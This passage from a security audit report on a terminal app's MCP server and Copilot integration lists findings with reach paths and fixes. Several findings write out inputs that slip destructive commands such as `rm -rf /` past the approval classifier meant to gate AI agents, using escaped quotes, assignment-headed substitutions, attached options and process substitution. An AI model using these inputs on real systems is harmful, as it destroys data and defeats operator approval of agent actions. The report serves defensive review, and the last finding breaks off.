- **到达路径**：session:data / session:binary event -> ZmodemService.consumeIncoming (frontend/src/services/zmodemService.ts:620, :581) -> handleReceive -> receiveOffer reads offer.get_details().name (zmodemService.ts:769) -> safeDownloadFilename validates it (zmodemService.ts:955-965: rejects '/', '\\', NUL, '.', '..' and, on Windows, reserved characters) but keeps C0/C1 controls and bidi formatting characters -> the same string is used both as the dialog text, defaultConfirmOverwrite(filename) -> ElMessageBox.confirm(message = filename) (zmodemService.ts:854), and as the overwrite target, finalSavePath = saveDir + filename (zmodemService.ts:773), later written by AppendFileBase64 in the flush path (zmodemService.ts:803) after the user approves.
- **缺失的控制**：No control-character / bidi stripping on a peer-supplied name before it becomes both the approval text and the file name. safeDownloadFilename (zmodemService.ts:955) is the only sanitizer on this path and it checks separators, dot segments and (Windows) reserved characters only. Sibling precedent in the same product strips these characters from attacker-chosen text shown in an approval prompt (MCPApprovalDialog, tracked as F-e2866f2af5).
- **影响**：A remote host can make the overwrite prompt display a file name that renders differently from the name actually written, so the operator approves replacing an existing file in the download directory other than the one they read in the dialog. The gain is limited to overwriting a file the attacker can name inside the chosen download directory, after a confirmation click.
- **前置条件**：The target path already exists so the overwrite prompt is shown, and the operator clicks overwrite.
- **影响面**：own
- **修复方向**：In safeDownloadFilename (zmodemService.ts:955), also reject or strip C0/C1 control characters and Unicode bidi formatting characters (U+202A-U+202E, U+2066-U+2069, U+FFFD), and use only that sanitized value for both the confirm dialog and finalSavePath.
- **核查理由**：safeDownloadFilename is the only sanitizer on this path and it checks separators, dot segments and Windows reserved characters only, while the same string is used both as the ElMessageBox text and as the name joined onto the download directory.
- **修复后验证**：`cd frontend && npx vitest run <相关测试文件> && npm run typecheck`；并确认 §0.2 对应加固未被削弱。

### 模块：backend/ai（15 条）

<a id="x-98db05c1d6"></a>
#### X-98db05c1d6 Backend risk splitter treats a backslash-escaped quote as a quoted span, so a command behind `;` grades read and runs with no approval dialog

- **等级**：高（`high`） · **置信**：high · **类别**：`approval-policy-bypass` · **来源步骤**：lifecycle pass
- **位置**：`backend/ai/mcp/risk.go:95`
- **二次核查**：已确认 · 证据 backend/ai/mcp/risk.go:95 (gate at backend/ai/mcp/tools.go:310-311)
- **攻击者**：An MCP client (P7) holding a token with the exec scope, or any model/tool call routed through the MCP server, controlling the `command` argument of `uniterm_exec` / `uniterm_exec_fg`
- **到达路径**：command `echo \" ; rm -rf /` -> tools_job.go:265 (toolUnitermExecBg) / tools_job.go:279 (toolUnitermExecFg) classifyCommand -> risk.go:81 splitSegments: risk.go:95 sets quote='"' on the escaped quote and risk.go:87-91 skips every later character, so the `;` is never a separator -> risk.go:206 head `echo` is on readOnlyHeads, no unsafe option (risk.go:230), no redirect target (risk.go:507) -> RiskRead returned -> tools.go:305 gateExec: needsDialog = risk >= RiskWrite is false under confirm_write (default, store/settings_store.go defaultExecutionMode) and confirm_dangerous -> tools.go:314 no dialog, tools.go:349 requestApproval never called -> backend/session/mcp_exec.go:134 MCPExec (SSH exec channel) / app_mcp.go:1227 StartForeground (PTY) hands the raw string to the remote or local shell, which runs `echo "` and then `rm -rf /`
- **缺失的控制**：splitSegments must skip a backslash-escaped character so `\"` and `\'` do not open a quoted span (and the mirror in frontend/src/services/agent.ts:156 has no quote tracking at all, so the two implementations disagree); the segment after the `;` must be classified on its own
- **影响**：The MCP agent runs arbitrary destructive commands on every host reachable through the operator's saved connections, and in foreground mode in the operator's own local shell, with no confirmation dialog, under the default confirm_write policy and under confirm_dangerous. The operator's policy contract ("a write command always prompts") is silently voided; the audit log records the run only after the fact.
- **前置条件**：MCP server enabled and an open session, a token with the exec scope (or a model/tool call routed through the MCP server), and the default confirm_write policy.
- **影响面**：other-users
- **修复方向**：In splitSegments, test for a preceding backslash (track `escaped` and `continue` past escaped bytes) before treating `'` or `"` as a quote delimiter, and add the same backslash handling to frontend/src/services/agent.ts splitSegments; add a regression case for `echo \" ; rm -rf /` to risk_test.go.
- **核查理由**：splitSegments opens a quoted span on the `"` of `\"` because it never skips a backslash-escaped character (risk.go:95), so the `;` and everything after it are swallowed into one segment; `echo` is on readOnlyHeads (risk.go:640) and has no unsafe option, so classifyCommand returns RiskRead and `needsDialog = risk >= RiskWrite` (tools.go:311) is false while the real shell runs both commands.
- **修复后验证**：`go test ./backend/ai/...`；并确认 §0.2 对应加固未被削弱。

<a id="x-1a2393a77a"></a>
#### X-1a2393a77a MCP command classifier returns read for an assignment-headed segment before classifying the substitution it carries, so an agent's destructive command runs with

- **等级**：高（`high`） · **置信**：high · **类别**：`approval-bypass` · **来源步骤**：variant search
- **位置**：`backend/ai/mcp/risk.go:131`
- **二次核查**：已确认 · 证据 backend/ai/mcp/risk.go:130-133 (isAssignment early return) with backend/ai/mcp/tools.go:311 (needsDialog = risk >= RiskWrite) and backend/ai/mcp/risk.go:263 (isAssignment)
- **攻击者**：P7, an external MCP agent holding any uniTerm MCP bearer token (the per-token scope is never checked, so every token can call the exec tool), and through it P3 when the provider drives that agent: it chooses the `command` argument of `exec_command` / `uniterm_exec`.
- **到达路径**：MCP client sends tools/call `exec_command` (registered backend/ai/mcp/tools.go:53 behind `scoped(ScopeExec, …)`, whose scope is documented as never enforced in docs/dev/2026-10-18-security-audit-findings.md:382) -> toolExecCommand takes in.Command (tools.go:238) -> classifyCommand (risk.go:55) -> splitSegments finds no `;`/newline/`|`/`&` inside a whitespace-free token such as `A=$(rm${IFS}-rf${IFS}~)`, so it stays one segment (risk.go:67, :81) -> stripWrappers leaves the single token as head because it only strips while len(rest)>1 (risk.go:281) -> classifySegment returns RiskRead at risk.go:131 because `isAssignment(head)` (risk.go:263) is true for any token containing `=` and no `<`/`>`, before hardNestedSnippets (risk.go:145), before the nested-snippet loop (risk.go:150-158), before the redirect targets (risk.go:170-176) and before the default-closed read-allowlist rule (risk.go:188-199) -> gateExec (tools.go:304) with the default `confirm_write` policy (backend/store/settings_store.go:593, app_mcp.go:992) computes needsDialog = risk >= RiskWrite = false (tools.go:311) and never calls requestApproval (tools.go:319) -> exec.MCPExec(in.Command, …) (tools.go:246) opens an exec cha
- **缺失的控制**：The `len(rest) == 0 || isAssignment(head)` early return is placed before the nested-snippet classification, redirect handling and the default-closed rule, so a segment whose head token merely looks like an assignment is graded read without inspecting the `$( … )` or backtick body inside it; the same ordering exists in the frontend mirror at frontend/src/services/agent.ts:493.
- **影响**：The agent gets arbitrary command execution on the operator's saved connection (SSH host, local shell, WSL, database jump host) with the operator's credentials and no approval dialog at all, under both the shipped default `confirm_write` and `confirm_dangerous`; the risk class computed at risk.go:131 is the only gate on the MCP exec path, so a prompt-injected or compromised agent reaches the remote shell silently. The same classifier result also feeds the two `uniterm_exec` variants (tools_job.go:265, :279) by the identical line.
- **前置条件**：The operator enabled the MCP server, issued an exec-scoped (or legacy full-scope) token, and a connected session exists for the tool to use.
- **影响面**：other-users
- **修复方向**：Move the assignment test after the nested/hard-nested/redirect classification in backend/ai/mcp/risk.go:131 (return read only when rest is empty, or when the token is an assignment with no `$(`, backtick, `>` or `<`), and apply the identical change at frontend/src/services/agent.ts:493 so the two rules stay byte-for-byte equivalent as their header comment requires.
- **核查理由**：In classifySegment the early return `if len(rest) == 0 || isAssignment(head)` (risk.go:130-133) fires before hardNestedSnippets, the nestedSnippets loop, redirect handling and the default-closed allowlist, and stripWrappers leaves a single whitespace-free token as head (loop condition len(rest)>1, risk.go:281), so `A=$(rm${IFS}-rf${IFS}~)` is graded RiskRead and the approval dialog the design promises (THREAT-MODEL S6-I2/S7, SECURITY.md trade-off N1 covers only genuinely read-class tools) never appears.
- **修复后验证**：`go test ./backend/ai/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-4cd891f614"></a>
#### F-4cd891f614 Read-class allowlist uses an exact-name deny-list of write options, so attached and uncovered write/exec options still grade `read`

- **等级**：高（`high`） · **置信**：medium · **类别**：`approval-bypass` · **来源步骤**：unit review
- **位置**：`backend/ai/mcp/risk.go:221`
- **二次核查**：已确认 · 证据 backend/ai/mcp/risk.go:221-249 (readUnsafeOptions / hasUnsafeReadOption), gateExec backend/ai/mcp/tools.go:311
- **攻击者**：P7, an external MCP agent holding an exec-scoped token (or P3 model output driving it), controlling the `command` argument
- **到达路径**：`command` = `sort -o/etc/passwd /etc/passwd` → backend/ai/mcp/tools_job.go:279 → risk.go:190 `isReadOnly("sort")` is true → risk.go:230 `hasUnsafeReadOption` compares the whole token at risk.go:243, so the attached short form `-oFILE` does not equal `-o`, and heads absent from `readUnsafeOptions` (`sort --compress-program`, `rg --pre`, `history -w`, `go env -w`, `npm audit --fix`) are not examined at all → `RiskRead` → backend/ai/mcp/tools.go:311 `gateExec` shows no dialog under the default `confirm_write` → job.go:295 the command is typed into the live session; that the host's GNU sort / ripgrep honour these options is the one inferred step
- **缺失的控制**：The read allowlist is closed for heads but open for options: only four heads have an unsafe-option table and matching is exact on the option name (or the part before `=`), so attached short options and every other read head's write/exec options pass as `read`
- **影响**：Unapproved file overwrite or arbitrary command execution on the session host under the default policy, without the confirmation dialog that is the only boundary for exec-class tokens
- **前置条件**：An operator-issued exec-scoped MCP token, a live connected session, and the default `confirm_write` (or `confirm_dangerous`) policy.
- **影响面**：other-users
- **修复方向**：Replace the deny-list with a per-head read-option allowlist (any option not listed grades at least `RiskWrite`) and treat an attached short option (token starting with a listed short flag such as `-o`, `-s`) as that flag; mirror it in frontend/src/services/agent.ts
- **核查理由**：`hasUnsafeReadOption` matches the lowercased option name exactly against a four-head table, so `sort -o/etc/passwd` never equals `-o`, and heads with no table entry are never examined; the segment therefore stays `RiskRead` and `gateExec` skips `requestApproval` (`risk >= RiskWrite`), so a write command executes with no dialog. The comment at risk.go:218-221 and the shared fixture (risk_cases.json:25, only the separated form `sort -o /tmp/out`) show the intended rule and the untested gap.
- **修复后验证**：`go test ./backend/ai/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-24dba3d6b2"></a>
#### F-24dba3d6b2 Process substitution `<(...)` / `>(...)` is not extracted, so an arbitrary command inside it is graded `read` and runs with no approval dialog

- **等级**：高（`high`） · **置信**：high · **类别**：`approval-bypass` · **来源步骤**：unit review
- **位置**：`backend/ai/mcp/risk.go:475`
- **二次核查**：已确认 · 证据 backend/ai/mcp/risk.go:472-497 (substitutions), risk.go:151, risk.go:188-196, risk.go:636-638; backend/ai/mcp/tools.go:304-322; app_mcp.go:1258; app_mcp.go:992
- **攻击者**：P7, an external MCP agent holding an exec-scoped token (or P3 model output driving it), controlling the `command` argument of `uniterm_exec` / `exec_command`
- **到达路径**：`command` = `cat <(rm -rf /)` → backend/ai/mcp/tools_job.go:279 `classifyCommand(in.Command)` → risk.go:67 `splitSegments` keeps it as one segment → risk.go:151 `nestedSnippets` → risk.go:475 `substitutions()` only recognises `$(` and backticks, so the `<(` body is never classified → risk.go:190 `isReadOnly("cat")` → `RiskRead` → backend/ai/mcp/tools.go:311 `gateExec` under the default policy `confirm_write` (app_mcp.go:992) returns nil with no prompt → app_mcp.go:1258 `StartWithScreen` → job.go:295 `pty.Write` types it into the live terminal, where the shell executes the substitution
- **缺失的控制**：`substitutions()` extracts `$( … )` and backticks but not the process-substitution forms `<( … )` and `>( … )`, so the inner command never reaches the recursive classification that `classifyNested` applies to the sibling form
- **影响**：Arbitrary command execution as the session user on the session host (the operator's own machine for a local session) with no operator approval under the shipped default policy; the same gap also hides the inner command from the audit/approval text
- **前置条件**：A valid bearer token with the exec scope (or a model-driven tool call), the shipped default policy confirm_write (or confirm_dangerous), and a session shell that expands process substitution (bash/zsh).
- **影响面**：own
- **修复方向**：In `substitutions()`, also extract `<(` / `>(` bodies (same depth scan as `$(`), and grade any segment containing an unterminated or unparsed `<(`/`>(` at least `RiskWrite`; mirror the change in frontend/src/services/agent.ts, which the header says must stay identical
- **核查理由**：substitutions() extracts only `$( ... )` and backticks, so nestedSnippets returns nothing for `cat <(rm -rf /)`; head `cat` is on the read allowlist, redirectTargets sees no '>', the segment grades RiskRead, and gateExec returns nil without a prompt under confirm_write before the command is written to the live PTY.
- **修复后验证**：`go test ./backend/ai/...`；并确认 §0.2 对应加固未被削弱。

<a id="x-c634703768"></a>
#### X-c634703768 uniterm_send_key hardcodes RiskWrite for the typed text, so a destructive command typed into a live shell skips the dialog under confirm_dangerous

- **等级**：中（`medium`） · **置信**：high · **类别**：`policy-evaluation-mismatch` · **来源步骤**：lifecycle pass
- **位置**：`backend/ai/mcp/tools_job.go:486`
- **二次核查**：已确认 · 证据 backend/ai/mcp/tools_job.go:486 (RiskWrite hardcoded), backend/ai/mcp/tools.go:312-313 (confirm_dangerous needs >= RiskDangerous)
- **攻击者**：An MCP client (P7) with an exec-scope token controlling the `input` argument of `uniterm_send_key` (send_enter defaults to true, tools_job.go:492)
- **到达路径**：input `rm -rf /` with send_enter unset -> tools_job.go:465 toolUnitermSendKey -> tools_job.go:486 gateExec(..., RiskWrite) with the risk constant, not classifyCommand(in.Input) -> tools.go:305 gateExec: under confirm_dangerous needsDialog = risk >= RiskDangerous is false -> tools.go:314 no dialog -> tools_job.go:492 env.SendKey types the text plus Enter into the live PTY, so the shell executes it; the mirrored renderer path (frontend/src/services/agent.ts:1666-1670) forces risk 'dangerous' for the same input and does prompt
- **缺失的控制**：The approval gate must classify the typed text (classifyCommand(in.Input), as every other exec path does) instead of forcing RiskWrite; the dangerous class must not be reachable through a constant
- **影响**：With the confirm_dangerous policy selected, an MCP agent executes any command in the operator's live interactive shell (root sessions included) with no dialog, while the identical command sent through uniterm_exec does prompt. The gain is bounded by the policy the operator chose, hence medium.
- **前置条件**：The operator selected the confirm_dangerous policy, an MCP token with exec capability was issued, and a live session exists.
- **影响面**：own
- **修复方向**：Replace the constant with `risk := classifyCommand(in.Input); if classifyDownloadPipe(in.Input) { risk = RiskDangerous }; if in.Control != "" { risk = RiskWrite }` before the gateExec call, matching frontend/src/services/agent.ts:1666-1670.
- **核查理由**：The handler passes the RiskWrite constant instead of classifyCommand(in.Input), so gateExec's confirm_dangerous branch (risk >= RiskDangerous) never fires; the renderer mirror for the same typed text deliberately forces risk 'dangerous' (frontend/src/services/agent.ts:1668) precisely so this can never run unattended.
- **修复后验证**：`go test ./backend/ai/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-193e27bdb8"></a>
#### F-193e27bdb8 Cached background results are never reaped, so an agent token grows backend memory without bound

- **等级**：中（`medium`） · **置信**：high · **类别**：`uncontrolled-resource-consumption` · **来源步骤**：unit review
- **位置**：`backend/ai/mcp/tools_job.go:540`
- **二次核查**：已确认 · 证据 backend/ai/mcp/tools_job.go:535-559
- **攻击者**：P7, an external MCP agent holding an exec-scoped token; it controls the command text and how many uniterm_exec calls it issues
- **到达路径**：uniterm_exec -> toolUnitermExecBg (tools_job.go:261) -> execBackground (tools_job.go:317) returns a sync-completed result -> cacheFinishedBackground (tools_job.go:540) stores a copy of stdout and stderr under a new bg- job id -> takeFinishedBackground (tools_job.go:557) deletes an entry only when that same job id is polled after its TTL
- **缺失的控制**：No sweeper and no size cap on Server.finishedBg: an entry is removed only by a later poll of the same job id after expiry, so a client that never polls leaves every result in the map for the life of the process
- **影响**：Each call retains up to 64 KiB of stdout plus 64 KiB of stderr; read-class commands need no dialog under the default confirm_write policy, so a token holder can add about 128 KiB per call to the heap of the single local backend process (A8) until it is exhausted
- **前置条件**：a valid exec-scoped MCP token, background exec mode, and commands that complete inside the 20 s sync timeout (read-graded commands need no dialog)
- **影响面**：own
- **修复方向**：Delete the entry once it has been served, or sweep expired entries and cap the map (for example evict the oldest entries when it exceeds a fixed count) inside cacheFinishedBackground
- **核查理由**：cacheFinishedBackground stores a copy keyed by a fresh `bg-` id with only an expiresAt stamp, and the sole delete is in takeFinishedBackground for the same id; unlike the neighbouring foregroundOutput cache (tools_job.go:105-108, time.AfterFunc) nothing reaps expired entries, so a client that never polls grows the heap by 128 KiB per call.
- **修复后验证**：`go test ./backend/ai/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-7655eddc4f"></a>
#### F-7655eddc4f Device-code `verification_uri` from the remote response is handed to the system browser opener without any scheme or host check

- **等级**：低（`low`） · **置信**：medium · **类别**：`untrusted-url-to-local-handler` · **来源步骤**：unit review
- **位置**：`backend/ai/copilot/manager.go:105`
- **二次核查**：已确认 · 证据 backend/ai/copilot/manager.go:105 (validation gap at backend/ai/copilot/auth.go:75)
- **攻击者**：P3 (the GitHub device-authorization endpoint, when malicious or compromised) controls `verification_uri`; the operator's renderer only calls `BeginCopilotSignIn`
- **到达路径**：`beginDeviceFlow` accepts any non-empty `verification_uri` from the response (backend/ai/copilot/auth.go:71-77) -> `BeginSignIn` passes it to `m.openURL` (backend/ai/copilot/manager.go:104-105) -> the binding wires that to `a.app.Browser.OpenURL(target)` (app_ai.go:3394-3396), which hands the string to the OS URL handler (inferred step: the Wails `Browser.OpenURL` implementation is outside this repository and performs no scheme filtering)
- **缺失的控制**：Only emptiness is validated; the URL is not required to be an https URL on github.com before it is opened locally
- **影响**：A hostile response can make the operator's machine launch an arbitrary URL or protocol handler through the OS shell/browser without the operator choosing it
- **前置条件**：The device-authorization response is hostile (compromise of github.com or a CA/TLS break) and the operator starts a Copilot sign-in.
- **影响面**：own
- **修复方向**：In `beginDeviceFlow`, parse `verification_uri` and reject it unless the scheme is `https` and the host is `github.com` (or `*.github.com`), before it reaches `openURL`
- **核查理由**：auth.go:75 rejects only empty values and manager.go:105 hands flow.VerificationURI straight to openURL, which app_ai.go:3395 wires to a.app.Browser.OpenURL; nothing in this repository restricts the scheme or host, though the same repository does restrict URLs elsewhere (app_ai.go validateLLMBaseURL, backend/update/validate.go).
- **修复后验证**：`go test ./backend/ai/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-f8f62403b7"></a>
#### F-f8f62403b7 The pending sign-in cap is checked and released before the device code is stored, so concurrent `BeginSignIn` calls exceed `maxPendingLogins`

- **等级**：低（`low`） · **置信**：medium · **类别**：`race-condition-on-limit` · **来源步骤**：unit review
- **位置**：`backend/ai/copilot/manager.go:124`
- **二次核查**：待定 · 证据 backend/ai/copilot/manager.go:124 (interleaving decided in go.mod:155 dependency)
- **攻击者**：A script running in the renderer (content the operator displays from a hostile endpoint or model output) that calls the `BeginCopilotSignIn` binding repeatedly and concurrently
- **到达路径**：`reservePendingSlot` prunes, compares `len(m.pendingLogin) >= maxPendingLogins` and returns with the mutex released (backend/ai/copilot/manager.go:124-132) -> the network round trip of `beginDeviceFlow` runs with no slot held (backend/ai/copilot/manager.go:89) -> each caller then inserts its own `pendingFlow` (backend/ai/copilot/manager.go:97-103); the inferred step is that each binding call runs in its own goroutine, so several calls pass the check before any insert
- **缺失的控制**：The cap is not reserved atomically: nothing is inserted or counted while the device-code request is in flight, so the bound of 8 live device codes that the comment at manager.go:23-25 promises does not hold under concurrency
- **影响**：More than 8 live device codes stay in process memory and more than 8 system browser windows are opened, for as many calls as the renderer can run at once, until each flow's TTL expires
- **前置条件**：The binding dispatcher runs each call in its own goroutine, and the renderer executes attacker-controlled script.
- **影响面**：own
- **修复方向**：Insert a placeholder entry (or an in-flight counter) for the flow under the same lock that performs the check, and replace it with the real flow once the device code arrives, releasing the slot on every error path
- **核查理由**：The check-then-insert gap is real in this code (manager.go:124 reservePendingSlot returns with the mutex released, manager.go:97 inserts only after beginDeviceFlow), but whether two calls can interleave depends on the Wails dispatch, which lives in the replaced module github.com/ys-ll/wails/v3 (go.mod:155) that is not in this repository.
- **修复后验证**：`go test ./backend/ai/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-7e3603892d"></a>
#### F-7e3603892d Copilot bearer token and inference requests go to the host named by the token response's `api` field, with no scheme or host check

- **等级**：低（`low`） · **置信**：high · **类别**：`server-side-request-forgery` · **来源步骤**：unit review
- **位置**：`backend/ai/copilot/token.go:41`
- **二次核查**：已确认 · 证据 backend/ai/copilot/token.go:41
- **攻击者**：P3 (the Copilot/GitHub provider endpoint, when malicious or compromised) controls the `api` field of the `/copilot_internal/v2/token` response; the operator's renderer only triggers the call
- **到达路径**：response body of `exchangeCopilotToken` decoded into `payload.API` (backend/ai/copilot/token.go:65-72) -> `copilotToken.apiBase()` returns it verbatim, falling back to the default only when empty (backend/ai/copilot/token.go:41-46) -> `PrepareCompletion` builds the request URL from it and sets `Authorization: Bearer <copilot token>` (backend/ai/copilot/inference.go:89-94), and `ListModels` does the same (backend/ai/copilot/inference.go:281-285)
- **缺失的控制**：No check that `api` is an https URL on a githubcopilot.com host; the sibling provider package validates a remote-supplied endpoint this way (`backend/ai/siwc/manager.go:566-570`: https scheme, host equal to the metadata host, no userinfo), and `app_ai.go:268-270` documents that the Copilot protocol "dial[s] a fixed upstream endpoint", which this code does not do
- **影响**：A hostile or compromised token endpoint chooses where the operator's short-lived Copilot bearer token is sent (including over plaintext http) and makes the local process issue POST/GET requests with the conversation body to an arbitrary host, including internal or loopback addresses
- **前置条件**：The token response is hostile, i.e. api.github.com or the token request is compromised or redirected - the host is a constant and TLS is not bypassed anywhere in the path.
- **影响面**：own
- **修复方向**：In `apiBase()` (or once in `exchangeCopilotToken`), parse the value and reject anything that is not `https` with a host ending in `.githubcopilot.com` (no userinfo), otherwise use `defaultAPIBase`
- **核查理由**：apiBase() returns the response's api field verbatim (:41-46) and PrepareCompletion builds the URL from it and attaches the bearer token (:89-94) with no scheme or host check, unlike the sibling siwc client (manager.go:566-570); the deciding fact lies outside this repository, so the finding is conditional on a hostile token endpoint.
- **修复后验证**：`go test ./backend/ai/...`；并确认 §0.2 对应加固未被削弱。

<a id="x-64956e1dcb"></a>
#### X-64956e1dcb Copilot bearer cache outlives account removal: a cache hit never re-checks that the account record still exists, and an in-flight exchange re-inserts the token

- **等级**：低（`low`） · **置信**：medium · **类别**：`revoked-state-accepted` · **来源步骤**：lifecycle pass
- **位置**：`backend/ai/copilot/token.go:112`
- **二次核查**：已确认 · 证据 backend/ai/copilot/token.go:112 (cache hit skips the account lookup); backend/ai/copilot/token.go:118-123 (exchange then put); backend/ai/copilot/manager.go:225-229 (drop then delete, no lock)
- **攻击者**：The renderer-driven Copilot chat path, racing the operator's DisconnectCopilotAccount
- **到达路径**：renderer chat protocol=copilot (app_ai.go:309) -> Manager.PrepareCompletion -> copilotTokenFor misses the cache, loadAccount succeeds (backend/ai/copilot/token.go:114-117) and exchangeCopilotToken goes to the network (backend/ai/copilot/token.go:118) -> operator calls DisconnectCopilotAccount (app_ai.go:3467) -> DisconnectAccount drops the cache (backend/ai/copilot/manager.go:227) then deletes the account record (backend/ai/copilot/manager.go:228) -> the in-flight exchange finishes and puts the token back (backend/ai/copilot/token.go:123) -> later copilotTokenFor calls return that token from the cache (backend/ai/copilot/token.go:112) without touching the store, so PrepareCompletion and ListModels keep succeeding for the removed account
- **缺失的控制**：The cache-hit path does not verify that the account record still exists, and copilotTokenFor's miss->exchange->put sequence is not serialized with DisconnectAccount's drop->delete (no per-account mutex; the drop at manager.go:227 only clears what is already there)
- **影响**：After the operator removes a Copilot account, a concurrent request keeps inference working against the Copilot gateway with that account's entitlement (the cached bearer stays valid until shortly before its expiry, tokenExpiryMargin about 25 minutes) and no further keychain read happens; the removed account continues to be used and billed.
- **前置条件**：a Copilot token exchange is in flight at the moment the account is removed
- **影响面**：own
- **修复方向**：Guard copilotTokenFor and DisconnectAccount with a per-account mutex, and on a cache hit re-read the account (or a per-account generation counter bumped by DisconnectAccount) and deny when the record is gone.
- **核查理由**：A cache hit returns without touching the store (token.go:112) and the miss -> exchange -> put sequence is not serialized with drop -> delete (manager.go:227-228), so a completed exchange revives the token for a removed account; the gain is the operator's own removed entitlement for one token lifetime, so low.
- **修复后验证**：`go test ./backend/ai/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-ef6993e478"></a>
#### F-ef6993e478 Finished foreground jobs are retained for the TTL with no cap on their number, so repeated read-class calls grow backend memory without bound

- **等级**：低（`low`） · **置信**：medium · **类别**：`resource-exhaustion` · **来源步骤**：unit review
- **位置**：`backend/ai/mcp/job.go:604`
- **二次核查**：已确认 · 证据 backend/ai/mcp/job.go:604 (no cap on finished jobs; only job.go:225 bounds running ones)
- **攻击者**：P7, an external MCP agent holding an exec-scoped token, controlling how many `uniterm_exec` calls it makes and which read-class command each runs
- **到达路径**：MCP tool call → backend/ai/mcp/tools_job.go:279 (a read-class command such as `seq 1 100000` needs no dialog) → app_mcp.go:1258 `StartWithScreen` → job.go:269 `r.jobs[job.ID] = job` → job.go:116 `appendLocked` caps each job at `defaultOutputCap` (256 KiB) but nothing caps the number of jobs → job.go:605 `scheduleReaper` keeps every finished job, its stdout and its `Screen` for `defaultJobTTL` (10 min); the only rate limit in the listener bounds approval dialogs (server.go:56-62), so the call rate is the inferred unbounded step
- **缺失的控制**：No bound on the number (or total bytes) of finished jobs retained in `Registry.jobs`; the concurrency limit at job.go:225 bounds only running jobs, and reaping is purely time-based
- **影响**：An exec-scoped client can drive the operator's single backend process toward memory exhaustion (each cheap call retains up to ~256 KiB plus a grid for ten minutes) until the TTL expires
- **前置条件**：An exec-scoped MCP token, a live session, and enough calls to accumulate jobs inside the 10-minute TTL.
- **影响面**：own
- **修复方向**：Add a cap in `Registry` on retained finished jobs (count or total output bytes per registry, evicting the oldest) in addition to the TTL, and clamp the caller-supplied `hardLimit` so `max(defaultJobTTL, hardLimit)` at job.go:388 cannot extend retention
- **核查理由**：Only running jobs are capped (job.go:225) and the only rate limit in the listener bounds approval dialogs (server.go:56-62), while finished jobs are removed only by the TTL timer (job.go:604-612) and nothing limits len(r.jobs); this is the unbounded-memory class the threat model lists as W6 for S7.
- **修复后验证**：`go test ./backend/ai/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-b75d0e1fc0"></a>
#### F-b75d0e1fc0 authMiddleware accepts a token from the stale in-memory map when the file-backed resolver denies it

- **等级**：低（`low`） · **置信**：high · **类别**：`improper-authentication` · **来源步骤**：unit review
- **位置**：`backend/ai/mcp/server.go:578`
- **二次核查**：已确认 · 证据 backend/ai/mcp/server.go:578
- **攻击者**：P7, the holder of a token that was revoked outside the app (mcp.json edited or deleted by hand)
- **到达路径**：Authorization: Bearer header (server.go:572) -> Env.ResolveToken (app_mcp.go:322) re-reads mcp.json and returns an empty name for a hash the file no longer holds -> server.go:578 treats an empty name as 'resolver absent' and consults s.tokens (server.go:580), which still holds the hash loaded at Start (app_mcp.go:135)
- **缺失的控制**：The in-memory fallback is consulted whenever the resolver returns no name, instead of only when Env.ResolveToken is nil, so the resolver's denial is overridden by state loaded earlier
- **影响**：A token removed from mcp.json out of band keeps full MCP access (A5, A3) until the endpoint is restarted; the UI revoke path refreshes both maps (app_mcp.go:286-288), so the precondition is an external revocation
- **前置条件**：The token is revoked by hand-editing mcp.json instead of through the UI, and the process is not restarted.
- **影响面**：own
- **修复方向**：Consult s.tokens only when s.env.ResolveToken == nil, and answer 401 whenever a non-nil resolver returns an empty name
- **核查理由**：authMiddleware consults s.tokens whenever the resolver returns an empty name (:578-586) instead of only when Env.ResolveToken is nil, and mcpResolveToken returns ("","") for a hash the reloaded file no longer holds, so the set loaded at Start (app_mcp.go:135) still authorises the request.
- **修复后验证**：`go test ./backend/ai/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-b024d11bab"></a>
#### F-b024d11bab Output-polling tools are registered without the token scope check their siblings have

- **等级**：低（`low`） · **置信**：high · **类别**：`improper-authorization` · **来源步骤**：unit review
- **位置**：`backend/ai/mcp/tools.go:58`
- **二次核查**：已确认 · 证据 backend/ai/mcp/tools.go:58
- **攻击者**：P7, an MCP agent holding a token scoped to `files` only (no `exec`)
- **到达路径**：tools.go:58 registers get_command_output with the bare handler, and tools_job.go:211 and :243 do the same for uniterm_exec_result -> toolGetCommandOutput (tools.go:266) resolves the job through Env.Commands and returns its output with no requireScope call, while connect, exec_command, interrupt_command and the uniterm_* action tools are wrapped in scoped(ScopeExec, ...) (tools.go:44, 53, 63)
- **缺失的控制**：scoped(...) on the two poll tools; they are the only non-discovery tools that reach session content without a capability check
- **影响**：A files-scoped token can read command output produced by an exec-scoped client (A4); the gain is limited because job ids are random UUIDs (mcp_exec.go:154, job.go:167), so the token must first learn an id
- **前置条件**：The token must learn a command/job id it never received: ids are uuid.New() (backend/session/mcp_exec.go:154) or uuid-based fg-/bg- ids, and no tool lists them; the job must still be live or within the 10-minute finished-background cache.
- **影响面**：own
- **修复方向**：Register both poll tools through scoped(...) with a class that `readonly` and `exec` tokens hold, so any other scope is refused
- **核查理由**：get_command_output (tools.go:58) and uniterm_exec_result (tools_job.go:211, :243) are registered with bare handlers, so toolGetCommandOutput/toolUnitermResult reach Env.Commands and MCPLatestOutput with no requireScope call, while every sibling exec tool is wrapped in scoped(ScopeExec,...); the scope field documents "readonly (discovery + output polling only)" as a class, but no check implements it, so a files-only token silently gains the read class. The gain stays small only because the id is an unguessable UUID.
- **修复后验证**：`go test ./backend/ai/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-c2e2223aab"></a>
#### F-c2e2223aab ChatGPT sign-in loopback callback consumes its single slot on the first request from any local process and checks no Host header

- **等级**：低（`low`） · **置信**：high · **类别**：`loopback-listener-dos` · **来源步骤**：unit review
- **位置**：`backend/ai/siwc/manager.go:137`
- **二次核查**：已确认 · 证据 backend/ai/siwc/manager.go:137
- **攻击者**：P6: any unprivileged local process or web page on the operator's machine that can open a TCP connection to a loopback port (including through DNS rebinding), sending a GET request it fully controls
- **到达路径**：loopback listener created at manager.go:124 with no Host/Origin check in the handler at manager.go:132-136 -> manager.go:137 callbackOnce.Do forwards the first request's query into the only slot of callbackCh and every later request is dropped -> manager.go:182 ValidateCallback rejects the unknown state and the deferred server.Shutdown at manager.go:146-150 closes the listener -> signIn returns an error and the flow ends
